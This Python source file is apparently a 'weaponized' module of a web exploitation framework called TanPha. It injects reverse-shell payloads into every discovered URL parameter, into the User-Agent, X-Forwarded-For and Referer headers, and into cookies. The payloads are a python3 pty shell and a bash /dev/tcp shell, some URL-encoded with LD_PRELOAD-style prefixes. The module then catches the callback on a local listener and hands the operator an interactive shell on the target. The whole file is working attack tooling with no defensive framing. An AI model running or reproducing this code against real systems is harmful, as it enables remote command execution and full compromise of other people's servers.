"""Weaponized Reverse Shell Module for TanPha V5.1 (PTY Interactive Fix)."""
import socket
import threading
import time
import html
import urllib.parse
import sys
from modules.base import BaseModule
from core.context import TargetContext, Evidence, Finding
from core.verification import VerificationResult, VerificationStatus
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

class WeaponizedModule(BaseModule):
    name = "Weaponized"
    module_id = "weaponize"
    version = "1.5 (PTY Interactive)"
    vulnerability_class = "RCE"
    default_impact = "FULL_SYSTEM_COMPROMISE"
    default_privilege = "SYSTEM"

    def __init__(self):
        super().__init__()
        self.lhost = "127.0.0.1"
        self.lport = 4444
        self.shell_caught = False
        self.shell_closed = threading.Event()

    def can_run(self, context: TargetContext) -> bool:
        return True

    @staticmethod
    def _servlet_url(url: str) -> str:
        p = urlparse(url)
        path = p.path
        if path.endswith(".html"):
            path = path[:-5]
        return f"{p.scheme}://{p.netloc}{path}"

    def _build_target_url(self, base_url, param, payload):
        parsed = urlparse(base_url)
        qs = parse_qsl(parsed.query, keep_blank_values=True)
        new_qs = [(k, v + payload) if k == param else (k, v) for k, v in qs]
        if not new_qs:
            new_qs = [(param, payload)]
        return urlunparse(parsed._replace(query=urlencode(new_qs, safe="")))

    def _start_listener(self):
        def listen():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                s.bind((self.lhost, self.lport))
                s.listen(1)
                print(f"\n      [*] Listener active on {self.lhost}:{self.lport}")
                print(f"      [*] Waiting for target to call back (Timeout: 20s)...")
                s.settimeout(20.0)
                
                conn, addr = s.accept()
                print(f"\n      \033[91m[!!!] SHELL RECEIVED FROM {addr[0]}:{addr[1]} [!!!]\033[0m")
                print(f"      \033[91mYou can now execute commands on the target.\033[0m")
                print(f"      \033[93mType 'exit' to close the shell.\033[0m\n")
                self.shell_caught = True
                
                while True:
                    sys.stdout.write("\033[92mshell>\033[0m ")
                    sys.stdout.flush()
                    cmd = sys.stdin.readline()
                    if not cmd:
                        break
                    if cmd.strip().lower() in ["exit", "quit"]:
                        break
                    conn.send(cmd.encode())
                    time.sleep(0.3) # Kasih waktu server buat respon
                    try:
                        # Set timeout biar nggak nge-block kalau server diem
                        conn.settimeout(2.0)
                        data = conn.recv(4096).decode(errors='ignore')
                        if data:
                            sys.stdout.write(data)
                            sys.stdout.flush()
                    except socket.timeout:
                        pass # Kalau server nggak jawab, lanjut aja
                    
                conn.close()
            except socket.timeout:
                print(f"\n      [-] Listener timed out. Target did not call back.")
            except Exception as e:
                print(f"\n      [-] Listener Error: {e}")
            finally:
                s.close()
                self.shell_caught = False
                self.shell_closed.set()

        t = threading.Thread(target=listen, daemon=True)
        t.start()

    def assess(self, context: TargetContext, auth_checker=None) -> list[Evidence]:
        evidence_pool = []
        
        print(f"\n      \033[93m[?] Enter your Public IP (or press Enter for 127.0.0.1):\033[0m")
        ip_input = input("      > ").strip()
        if ip_input:
            self.lhost = ip_input
            
        print(f"      [*] Using Listener: {self.lhost}:{self.lport}")
        
        self._start_listener()
        time.sleep(1)

        # Payloads dengan pty.spawn biar interactive beneran
        python_payload = f"python3 -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{self.lhost}\",{self.lport}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);pty.spawn(\"sh\");'"
        
        bash_payload = f"/data/data/com.termux/files/usr/bin/bash -c '/data/data/com.termux/files/usr/bin/bash -i >& /dev/tcp/{self.lhost}/{self.lport} 0>&1'"
        
        std_payloads = [
            f"; {python_payload}", f"| {python_payload}",
            f"; {bash_payload}", f"| {bash_payload}"
        ]
        
        encoded_py = urllib.parse.quote_plus(python_payload)
        encoded_bash = urllib.parse.quote_plus(bash_payload)
        
        env_payloads = [
            f"FOO=echo+Injection%3B{encoded_py}", f"LD_PRELOAD=echo+Injection%3B{encoded_py}",
            f"X=echo+Injection%3B{encoded_py}", f"FOO=%3B{encoded_py}", f"LD_PRELOAD=%3B{encoded_py}",
            f"FOO=echo+Injection%3B{encoded_bash}", f"LD_PRELOAD=echo+Injection%3B{encoded_bash}"
        ]

        # Fase 1, 2, 3 (sama kayak sebelumnya)
        for param in context.discovery.parameters:
            for payload in std_payloads:
                print(f"      [>] Firing Shell on param '{param}'...")
                target_url = self._build_target_url(context.target.base_url, param, payload)
                context.http_client.request("GET", target_url, target_param=param, auth_checker=auth_checker, bypass_mutation=True, timeout=5)
                if self.shell_caught: break
            if self.shell_caught: break

        if not self.shell_caught:
            print(f"      [>] Param failed. Trying Header injection...")
            target = self._servlet_url(context.target.base_url)
            for header in ["User-Agent", "X-Forwarded-For", "Referer"]:
                for payload in std_payloads:
                    print(f"      [>] Firing Shell on header '{header}'...")
                    context.http_client.request("GET", target, headers={header: payload}, auth_checker=auth_checker, bypass_mutation=True, timeout=5)
                    if self.shell_caught: break
                if self.shell_caught: break

        if not self.shell_caught:
            print(f"      [>] Header failed. Trying Cookie injection (Env-Var)...")
            cookie_names = list(context.discovery.parameters)
            try:
                base_res = context.http_client.request("GET", context.target.base_url, auth_checker=auth_checker, bypass_mutation=True)
                if base_res and base_res.success and base_res.response:
                    for set_cookie in base_res.response.headers.get("Set-Cookie", "").split(","):
                        cname = set_cookie.split("=")[0].strip()
                        if cname and cname not in cookie_names:
                            cookie_names.append(cname)
            except Exception: pass

            for cookie_name in cookie_names:
                for payload in env_payloads:
                    print(f"      [>] Firing Shell on cookie '{cookie_name}'...")
                    try:
                        context.http_client.session.cookies.clear()
                    except Exception: pass
                    
                    context.http_client.request("POST", target, headers={"Cookie": f"{cookie_name}={payload}"}, data="", auth_checker=auth_checker, bypass_mutation=True, timeout=5)
                    if self.shell_caught: break
                if self.shell_caught: break

        if self.shell_caught:
            print(f"\n      \033[93m[*] Shell is active. Type 'exit' in the shell to continue the scan.\033[0m")
            self.shell_closed.wait() # Nahan thread utama
        else:
            time.sleep(5)
        
        if self.shell_caught or self.shell_closed.is_set():
            evidence_pool.append(Evidence(
                attempt_id="weaponized_rce", module_id=self.module_id, module_version=self.version,
                location=context.target.base_url, parameter="RCE", outcome="FULL_COMPROMISE",
                reason_code="REVERSE_SHELL", reason_detail="Reverse shell successfully established",
                confidence=1.0, evidence_text="Target called back to listener", assess_payload="reverse_shell"
            ))

        return evidence_pool

    def verify(self, context: TargetContext, evidence: Evidence, auth_checker=None) -> VerificationResult:
        if evidence.reason_code == "REVERSE_SHELL":
            return VerificationResult(VerificationStatus.VALIDATED, 1.0, "RCE_CONFIRMED", "Reverse shell successfully caught.", verify_payload=evidence.assess_payload)
        return VerificationResult(VerificationStatus.REJECTED, 0.0, "FAILED", "Not vuln")

    def exploit(self, context: TargetContext, finding: Finding):
        print("\n[***] FULL SYSTEM COMPROMISE [***]")
